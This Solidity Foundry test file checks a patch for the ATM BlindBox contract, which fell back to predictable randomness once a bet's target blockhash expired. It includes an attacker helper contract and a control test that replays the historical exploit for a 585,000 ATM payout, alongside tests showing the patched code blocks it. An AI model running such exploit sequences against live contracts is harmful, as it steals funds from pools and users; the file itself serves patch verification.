// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import {ATMBlindBox} from "./2026-03-ATMBlindBox.sol";

// Patch verification for ATM BlindBox (March 2026): predictable fallback RNG once
// blockhash(bet.blockNum + 2) has expired.
//
// The fix (patch/fix.diff): _trySettle() no longer substitutes
// keccak256(block.prevrandao, betId, block.timestamp) when the target blockhash is gone;
// a bet whose seed expired settles as a loss. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/contracts/BlindBoxV2.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-03-ATMBlindBox_exp --match-path test/ATMBlindBox_patch.sol -vv

interface IERC20P {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IBlindBoxP {
    function nextBetId() external view returns (uint256);
    function cachedBlockHash(uint256 blockNumber) external view returns (bytes32);
    function bets(uint256 betId)
        external
        view
        returns (address user, uint256 amount, uint256 blockNum, uint256 oddDigit, bool settled);
    function settle(uint256 betId) external;
}

address constant P_ATTACKER = 0x3f9Bd963641e969Fc0c9Ddf1c67e210e84915b7D;
address constant P_BLINDBOX = 0x1F8336aEF584795E282FECe8DE356BaBD7734c59;
address constant P_ATM = 0x9C86F45905868317baCB8f442653d5E9a6888888;
address constant P_DEAD = 0x000000000000000000000000000000000000dEaD;

/// The helper from test/ATMBlindBox_exp.sol (ATMBlindBoxHelper), copied so it can run
/// against both versions.
contract BlindBoxAttackHelper {
    address private immutable owner;

    constructor(address owner_) {
        owner = owner_;
    }

    function placeLargeBet(uint256 amount) external {
        require(msg.sender == owner, "only owner");
        IERC20P(P_ATM).transfer(P_DEAD, amount);
    }

    function settleBet(uint256 betId) external {
        require(msg.sender == owner, "only owner");
        IBlindBoxP(P_BLINDBOX).settle(betId);
    }

    function withdrawATM() external {
        require(msg.sender == owner, "only owner");
        IERC20P(P_ATM).transfer(owner, IERC20P(P_ATM).balanceOf(address(this)));
    }
}

contract ATMBlindBoxPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1f8336aef584795e282fece8de356babd7734c59.hex";
    IERC20P constant atm = IERC20P(P_ATM);
    IBlindBoxP constant blindBox = IBlindBoxP(P_BLINDBOX);
    uint256 constant BET = 300_000 ether;
    uint256 constant BET_ID = 0x1410; // 5136, nextBetId at the fork block
    bytes32 constant SALT = keccak256("ATMBlindBox_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 87_517_071);
        vm.label(P_BLINDBOX, "ATM BlindBox");
        vm.label(P_ATM, "ATM");
        vm.label(P_DEAD, "ATM DEAD payout pool");
    }

    function _applyPatch() internal {
        vm.etch(P_BLINDBOX, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Steps 1-3 of test/ATMBlindBox_exp.sol: fund the helper, open the 300,000 ATM
    /// even-parity bet at block 87,517,072, then move to block 87,517,892 (target blockhash
    /// expired) with the historical winning fallback inputs.
    function _openBetAndWaitForExpiry() internal returns (BlindBoxAttackHelper helper) {
        helper = new BlindBoxAttackHelper{salt: SALT}(P_ATTACKER); // CREATE2: the fork state has code at the CREATE address
        deal(P_ATM, address(helper), BET);

        vm.roll(87_517_072);
        vm.warp(1_773_931_227);
        assertEq(blindBox.nextBetId(), BET_ID, "historical delayed bet id");
        vm.prank(P_ATTACKER, P_ATTACKER);
        helper.placeLargeBet(BET);

        (, uint256 amount, uint256 betBlock, uint256 parity, bool settled) = blindBox.bets(BET_ID);
        assertEq(amount, BET, "recorded bet amount");
        assertEq(parity, 0, "even parity");
        assertFalse(settled, "bet open");

        vm.roll(87_517_892);
        vm.warp(1_773_931_596);
        vm.prevrandao(bytes32(uint256(0x12c)));
        assertEq(blockhash(betBlock + 2), bytes32(0), "target blockhash expired");
        bytes32 fallbackSeed = keccak256(abi.encodePacked(block.prevrandao, BET_ID, block.timestamp));
        assertEq(uint256(fallbackSeed) % 16, 2, "the old fallback seed would win (even)");
    }

    /// Control: the original BlindBox pays 1.95x on the expired bet.
    function test_vulnerable_expiredBetPaysOut() public {
        BlindBoxAttackHelper helper = _openBetAndWaitForExpiry();
        uint256 deadBefore = atm.balanceOf(P_DEAD);

        vm.prank(P_ATTACKER, P_ATTACKER);
        helper.settleBet(BET_ID);
        vm.prank(P_ATTACKER, P_ATTACKER);
        helper.withdrawATM();

        uint256 received = atm.balanceOf(P_ATTACKER);
        emit log_named_decimal_uint("vulnerable: attacker received ATM", received, 18);
        emit log_named_decimal_uint("vulnerable: dEaD pool lost ATM", deadBefore - atm.balanceOf(P_DEAD), 18);
        assertEq(received, (BET * 195) / 100, "585,000 ATM payout");
        assertGt(received - BET, 280_000 ether, "net ATM profit");
    }

    /// The patched BlindBox: the same expired bet settles as a loss; no ATM leaves dEaD.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BlindBoxAttackHelper helper = _openBetAndWaitForExpiry();
        uint256 deadBefore = atm.balanceOf(P_DEAD);

        vm.prank(P_ATTACKER, P_ATTACKER);
        helper.settleBet(BET_ID);

        (,,,, bool settled) = blindBox.bets(BET_ID);
        assertTrue(settled, "bet is settled (as a loss), cannot be re-rolled later");
        assertEq(atm.balanceOf(address(helper)), 0, "no payout");
        assertEq(atm.balanceOf(P_DEAD), deadBefore, "dEaD pool keeps its ATM");
        assertEq(blindBox.cachedBlockHash(87_517_074), bytes32(0), "no fallback seed cached");

        // The sweep has nothing to send: ATM rejects the zero transfer with E(6).
        vm.prank(P_ATTACKER, P_ATTACKER);
        vm.expectRevert(abi.encodeWithSignature("E(uint8)", uint8(6)));
        helper.withdrawATM();
        assertEq(atm.balanceOf(P_ATTACKER), 0, "attacker received nothing");
        emit log_named_decimal_uint("patched: attacker received ATM", atm.balanceOf(P_ATTACKER), 18);
        emit log_named_decimal_uint("patched: dEaD pool lost ATM", deadBefore - atm.balanceOf(P_DEAD), 18);
    }

    /// The Playground's single-call exploit (test/2026-03-ATMBlindBox.sol, settleAndWithdraw)
    /// against the patched code: the attack transaction reverts with E(6).
    function test_patched_playgroundExploitReverts() public {
        _applyPatch();
        ATMBlindBox exploit = new ATMBlindBox{salt: SALT}(P_ATTACKER);
        deal(P_ATM, address(exploit), BET);
        vm.roll(87_517_072);
        vm.warp(1_773_931_227);
        vm.prank(P_ATTACKER, P_ATTACKER);
        exploit.placeLargeBet(BET);
        vm.roll(87_517_892);
        vm.warp(1_773_931_596);
        vm.prevrandao(bytes32(uint256(0x12c)));
        uint256 deadBefore = atm.balanceOf(P_DEAD);

        vm.prank(P_ATTACKER, P_ATTACKER);
        vm.expectRevert(abi.encodeWithSignature("E(uint8)", uint8(6)));
        exploit.settleAndWithdraw(BET_ID);
        assertEq(atm.balanceOf(P_ATTACKER), 0, "attacker received nothing");
        assertEq(atm.balanceOf(P_DEAD), deadBefore, "dEaD pool keeps its ATM");
    }

    /// The patched BlindBox still settles bets from blockhash(N+2) inside the 256-block
    /// window: a matching parity is paid 1.95x, a mismatch pays nothing.
    function test_patched_settlesFromBlockhashInWindow() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(P_ATM, alice, 1_000 ether); // 1000.0 ATM -> last 0.1-ATM digit 0 -> even
        deal(P_ATM, bob, 1_000.1 ether); // 1000.1 ATM -> last digit 1 -> odd

        vm.roll(87_517_072);
        vm.warp(1_773_931_227);
        uint256 aliceBet = blindBox.nextBetId();
        vm.prank(alice, alice);
        atm.transfer(P_DEAD, 1_000 ether);
        uint256 bobBet = blindBox.nextBetId();
        vm.prank(bob, bob);
        atm.transfer(P_DEAD, 1_000.1 ether);
        (,, uint256 betBlock, uint256 aliceParity,) = blindBox.bets(aliceBet);
        (,,, uint256 bobParity,) = blindBox.bets(bobBet);
        assertEq(aliceParity, 0, "alice even");
        assertEq(bobParity, 1, "bob odd");

        // Block N+2 is mined with a hash whose low hex digit is even (0x...2).
        vm.roll(betBlock + 3);
        vm.setBlockhash(betBlock + 2, bytes32(uint256(0xabcdef12)));
        assertEq(uint256(blockhash(betBlock + 2)) % 16, 2, "even result");

        uint256 deadBefore = atm.balanceOf(P_DEAD);
        blindBox.settle(aliceBet);
        blindBox.settle(bobBet);

        assertEq(atm.balanceOf(alice), 1_950 ether, "alice wins 1.95x");
        assertEq(atm.balanceOf(bob), 0, "bob loses");
        assertEq(deadBefore - atm.balanceOf(P_DEAD), 1_950 ether, "pool pays only the winner");
        assertEq(blindBox.cachedBlockHash(betBlock + 2), bytes32(uint256(0xabcdef12)), "real seed cached");
        (,,,, bool aliceSettled) = blindBox.bets(aliceBet);
        (,,,, bool bobSettled) = blindBox.bets(bobBet);
        assertTrue(aliceSettled && bobSettled, "both settled");
        emit log_named_decimal_uint("patched: alice payout ATM", atm.balanceOf(alice), 18);
    }
}
